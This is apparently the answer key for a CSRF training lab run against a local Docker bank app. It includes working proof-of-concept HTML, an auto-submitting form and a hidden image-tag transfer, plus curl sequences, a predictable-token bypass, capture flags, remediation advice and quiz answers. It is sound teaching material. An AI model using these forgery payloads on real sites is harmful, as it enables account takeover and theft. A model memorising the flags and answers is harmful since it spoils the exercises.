# Answers: Cross-Site Request Forgery (CSRF)

Course: WEB-200 (Web Attacks with Kali Linux) · Module 03 · Level 200 (OSWA)

Worked solutions to `lab/README.md`. Start the target and set up the attacker site first:

```bash
cd ../lab
docker compose up -d --build                        # bank at http://127.0.0.1:8080
echo "127.0.0.1 evil.local" | sudo tee -a /etc/hosts
```

Finished PoC pages referenced below live in `poc/`. Copy the one you need into `../lab/attacker/`
and serve that directory with `python3 -m http.server 9000 --bind 127.0.0.1`.

**Flags**
- e-mail CSRF: `WEB200-CSRF{f0rged_p0st_changed_the_email}`
- transfer CSRF: `WEB200-CSRF{g3t_req_quietly_m0ved_the_money}`

Browse `/reset` (or `curl http://127.0.0.1:8080/reset`) between exercises for a clean account.

---

## Exercise 1 — Inventory the state-changing actions

Logging in and exercising the app (level low) yields two state-changing requests:

```
POST /account/email        body: email=<new>                 -> changes profile e-mail
GET  /account/transfer     query: ?to=<name>&amount=<int>     -> moves money
```

**Answer.** Two state changes. `/account/email` is a **POST**; `/account/transfer` performs a state
change over **GET**, which is both easy to forge (just a URL) and a design smell in its own right —
writes should never ride on GET. Everything else (`/`, `/account`, `/security` GET) is read-only.

## Exercise 2 — Judge each action's CSRF exposure

Read the session cookie set at login:

```bash
curl -s -i -c jar -d 'username=victim&password=hunter2' http://127.0.0.1:8080/login | grep -i set-cookie
# Set-Cookie: sid=...; Secure; HttpOnly; Path=/; SameSite=None
```

Inspect each state-changing request for a token (at level low there is none in either).

**Answer (level low).**

| Action | Token? | Cookie SameSite | Forgeable cross-site? |
|--------|--------|-----------------|-----------------------|
| `POST /account/email` | none | `None` | **Yes** — no token, cookie sent on cross-site POST |
| `GET /account/transfer` | none | `None` | **Yes** — no token, cookie sent on cross-site sub-resource GET |

`SameSite=None` means the browser attaches the session cookie to cross-site POSTs **and** `<img>`
sub-resource GETs, so both PoC styles will fire. (Had it been the `Lax` default, the POST and the
`<img>` GET would both be blocked by the browser, and only a top-level-navigation GET would work.)

## Exercise 3 — Prove the server-side flaw with `curl`

```bash
# 1) victim session into a cookie jar
curl -s -c jar -d 'username=victim&password=hunter2' http://127.0.0.1:8080/login -o /dev/null
# 2) forge the e-mail change -- NO token supplied, request built entirely from outside
curl -s -b jar -d 'email=attacker@evil.local' http://127.0.0.1:8080/account/email -o /dev/null
# 3) confirm the side effect
curl -s -b jar http://127.0.0.1:8080/account | grep -i 'Current e-mail'
```

```
Current e-mail: <b>attacker@evil.local</b>
```

**Answer.** The server changed the e-mail with no proof of intent — no token, no origin check. This
isolates the flaw at the **server** layer, independent of any browser `SameSite` behaviour: the
application simply trusts the session cookie as evidence that the user meant to act. (`curl` sends the
cookie regardless of `SameSite`, which is a browser-only rule.)

## Exercise 4 — Forge a POST with an auto-submitting form

Use `poc/email-csrf.html`:

```html
<body onload="document.forms[0].submit()">
  <form action="http://127.0.0.1:8080/account/email" method="POST">
    <input type="hidden" name="email" value="attacker@evil.local">
  </form>
</body>
```

```bash
cp ../answers/poc/email-csrf.html ../lab/attacker/      # from the lab dir
cd ../lab/attacker && python3 -m http.server 9000 --bind 127.0.0.1
```

Reset the account, make sure you are logged in at `http://127.0.0.1:8080` (level low), then browse
`http://evil.local:9000/email-csrf.html`. The form auto-submits cross-site.

**Answer.** `/account` now shows `attacker@evil.local` and the captured flag:

```
WEB200-CSRF{f0rged_p0st_changed_the_email}
```

In DevTools → Network, the POST to `127.0.0.1:8080` shows the `sid` cookie attached even though the
initiator was `evil.local` — because the cookie is `SameSite=None`. The victim did nothing but open a
page.

## Exercise 5 — Forge a GET with an `<img>` tag

Reset (`/reset`). Use `poc/transfer-csrf.html`:

```html
<img src="http://127.0.0.1:8080/account/transfer?to=mallory&amount=500" style="display:none">
```

Serve it and browse `http://evil.local:9000/transfer-csrf.html` while logged in.

**Answer.** The browser auto-loads the "image", which is really the transfer. `/account` shows:

```
Balance: <b>$500</b>        payee mallory($500)
WEB200-CSRF{g3t_req_quietly_m0ved_the_money}
```

No form and no JavaScript were needed — the state-changing GET is the softest CSRF target there is.

## Exercise 6 — Defeat a weak token (medium level)

Set level to **medium** (`/security`) and reset. The e-mail form now carries:

```html
<input type="hidden" name="user_token" value="b824eb973de0481a30c3a4ded475a1dc">
```

Investigate it: reload the page and it is identical; log in from a second browser profile and it is
*still identical*. It is therefore **not random and not session-bound**. It is in fact
`md5("acme-static-salt:" + username)` — derivable from the (known) username:

```bash
python3 -c "import hashlib;print(hashlib.md5(b'acme-static-salt:victim').hexdigest())"
# b824eb973de0481a30c3a4ded475a1dc
```

(a) **Bypass the token** with `poc/email-csrf-medium.html`, which hard-codes that value, and load it
from `evil.local`. (b) The GET transfer endpoint was never given a token at all, so
`poc/transfer-csrf.html` from Exercise 5 **still works unchanged** at medium.

Deterministic confirmation with `curl`:

```bash
curl -s -c jar -d 'username=victim&password=hunter2' http://127.0.0.1:8080/login -o /dev/null
curl -s -b jar -d 'level=medium' http://127.0.0.1:8080/security -o /dev/null
TOKEN=b824eb973de0481a30c3a4ded475a1dc
curl -s -b jar --data-urlencode 'email=attacker@evil.local' --data-urlencode "user_token=$TOKEN" \
     http://127.0.0.1:8080/account/email -o /dev/null
curl -s -b jar 'http://127.0.0.1:8080/account/transfer?to=mallory&amount=500' -o /dev/null
curl -s -b jar http://127.0.0.1:8080/account | grep -o 'WEB200-CSRF{[^}]*}'
```

```
WEB200-CSRF{f0rged_p0st_changed_the_email}
WEB200-CSRF{g3t_req_quietly_m0ved_the_money}
```

**Answer.** Both flags recovered at **medium**. Why the token is no defense, in one sentence: *it is
predictable (a hash of the known username) and not bound to the victim's session, so the attacker can
compute a valid token without reading anything — and the transfer endpoint has no token at all.*

## Exercise 7 — Confirm the defenses hold (high level) and write the fix

Set level to **high** and reset. Re-run the Exercise 4/5/6 PoCs unchanged — nothing works, and no
flags appear. Why each PoC fails:

- **The session cookie is now `SameSite=Strict`.** The browser attaches it to *no* cross-site request,
  so the forged POST and `<img>` GET from `evil.local` arrive with **no session** at all → `401`.
  (Confirm in DevTools: the cross-site request shows no `sid` cookie.)
- **The token is now per-session random** (`secrets.token_urlsafe`, constant-time compared) — the
  predictable value from medium is rejected.
- **An Origin/Referer check** rejects any state-changing request whose `Origin` is not the bank's own,
  so even a request that somehow carried a cookie is refused with `403`.

Deterministic check that the server now refuses cross-origin writes even when the cookie is forced on:

```bash
curl -s -c jar -d 'username=victim&password=hunter2' http://127.0.0.1:8080/login -o /dev/null
curl -s -b jar -d 'level=high' http://127.0.0.1:8080/security -o /dev/null
curl -s -b jar -o /dev/null -w '%{http_code}\n' \
     -H 'Origin: http://evil.local:9000' \
     --data-urlencode 'email=attacker@evil.local' --data-urlencode 'user_token=wrong' \
     http://127.0.0.1:8080/account/email            # 403
curl -s -b jar -o /dev/null -w '%{http_code}\n' \
     -H 'Origin: http://evil.local:9000' \
     'http://127.0.0.1:8080/account/transfer?to=mallory&amount=500'   # 403
```

**Remediation note (the deliverable).** To fix the low/medium app:

- **Add a per-session, unpredictable anti-CSRF token to every state-changing request and validate it
  server-side with a constant-time compare.** Closes the missing-token (low) and predictable/
  not-session-bound-token (medium) flaws. Apply it to the transfer endpoint too, not just the e-mail
  form.
- **Never change state on GET.** Make `/account/transfer` a POST so `SameSite` and the token have
  something to protect. Closes the `<img>`/navigation GET-CSRF vector.
- **Set the session cookie `SameSite=Lax` at minimum (`Strict` for this banking context), plus
  `Secure` and `HttpOnly`.** Neutralises cross-site POST and sub-resource GET forgery at the browser.
- **Validate `Origin`/`Referer` against an allow-list for writes, and re-authenticate sensitive
  actions** (require the current password to change e-mail or move money). Defence in depth, and it
  blocks even an XSS-driven same-origin forgery from silently taking over the account.

---

## Self-check quiz

1. Why does the Same-Origin Policy fail to prevent CSRF?
2. The lab target's cookie is `SameSite=None` at level low. If it were the modern `Lax` default
   instead, which of the two PoCs (POST form, `<img>` GET) would stop working, and which GET variant
   would still succeed?
3. Why is `127.0.0.1:8080` vs `127.0.0.1:9000` *not* a valid cross-site setup for a CSRF test, and
   what did the lab do about it?
4. In Exercise 6 the e-mail form had a token, yet CSRF still worked. Name the two independent reasons.
5. You find a state-changing POST with no anti-CSRF token. In DevTools the response carries
   `Access-Control-Allow-Origin: *`. Does that CORS header make the CSRF easier, harder, or neither —
   and why?
6. An application has a solid per-request CSRF token on every form. It also has a reflected XSS on a
   search page. Can you still change the victim's e-mail against their will? Explain.
7. What is the practical difference between `SameSite=Lax` and `SameSite=Strict` for a user, and why
   might a bank still choose `Strict`?
8. Give two log signatures a defender could use to detect a CSRF campaign, given that the request is
   made by the victim's own authenticated browser.
9. Why does re-authentication (asking for the current password) stop account takeover even when a
   CSRF token is missing *and* even when the attacker has same-origin XSS?

### Quiz answers

1. SOP restricts a cross-origin page from **reading the response** of a request; it does not stop the
   request from being **sent**, nor stop the browser from attaching cookies to it. CSRF only needs the
   side effect of the request, not its response, so SOP is irrelevant to it.
2. Under `Lax`, the **POST form** PoC and the **`<img>` sub-resource GET** PoC both stop working — the
   browser won't attach the cookie to a cross-site POST or sub-resource. A **top-level GET navigation**
   (a link the victim clicks, or a `window.location`/redirect to the state-changing URL) would still
   send the cookie under `Lax`, so that variant would still succeed — which is why state-changing GETs
   remain dangerous even with `Lax`.
3. `SameSite` keys on the registrable **site** (eTLD+1), not the origin; ports and schemes don't
   count, so both are the *same site* `127.0.0.1` and the browser would treat the request as
   same-site, never exercising `SameSite`. The lab adds `127.0.0.1 evil.local` to the hosts file so the
   attacker page is served from the genuinely different site `evil.local`.
4. (i) The token was **predictable and not session-bound** — `md5("acme-static-salt:" + username)`,
   reproducible from the known username. (ii) The **GET transfer endpoint had no token at all**, so it
   was forgeable regardless.
5. **Neither** — it does not make CSRF easier *or* harder. CORS governs whether the attacker's JS may
   *read* a cross-origin response; the CSRF PoC (form/`<img>`) never reads the response and doesn't
   even trigger a preflight. CSRF and CORS are different bugs on different axes (write-blind vs
   read-leak). A permissive CORS policy would be its own (read-side) finding.
6. **Yes.** XSS runs your JavaScript *inside the target origin*, so it can read the per-request token
   straight out of the DOM/response and submit a same-origin request that passes every CSRF check
   (and `SameSite`, since it's same-site). CSRF tokens do not mitigate XSS; XSS defeats CSRF defenses.
7. `Lax` still sends the cookie when the user arrives via a **top-level GET navigation** (e.g. clicking
   a link from an external site), so the user stays "logged in" when following inbound links; `Strict`
   sends it on **no** cross-site request, so following an external link lands the user logged *out*
   until they navigate within the site. A bank may accept that worse UX for `Strict` because it closes
   the top-level-navigation GET-CSRF gap entirely on its most sensitive session.
8. Any two of: state-changing requests with an **external or absent `Origin`/`Referer`** when the app
   normally sends its own; a **burst of identical state changes** across many users (same target value,
   e.g. the same attacker e-mail/payee) in a short window; sensitive writes with **no preceding read**
   of the corresponding form in that session; `<img>`/sub-resource-style GETs hitting state-changing
   endpoints; clustered 403s from the Origin/Referer WAF rule.
9. Re-authentication requires a secret the attacker does not possess — the **current password**. A
   forged request (CSRF) can't supply it, and even same-origin XSS can only read what's in the page,
   not the password the user never typed on that page. So the sensitive action cannot complete without
   a credential the attacker can't obtain, breaking the takeover regardless of token/XSS status.
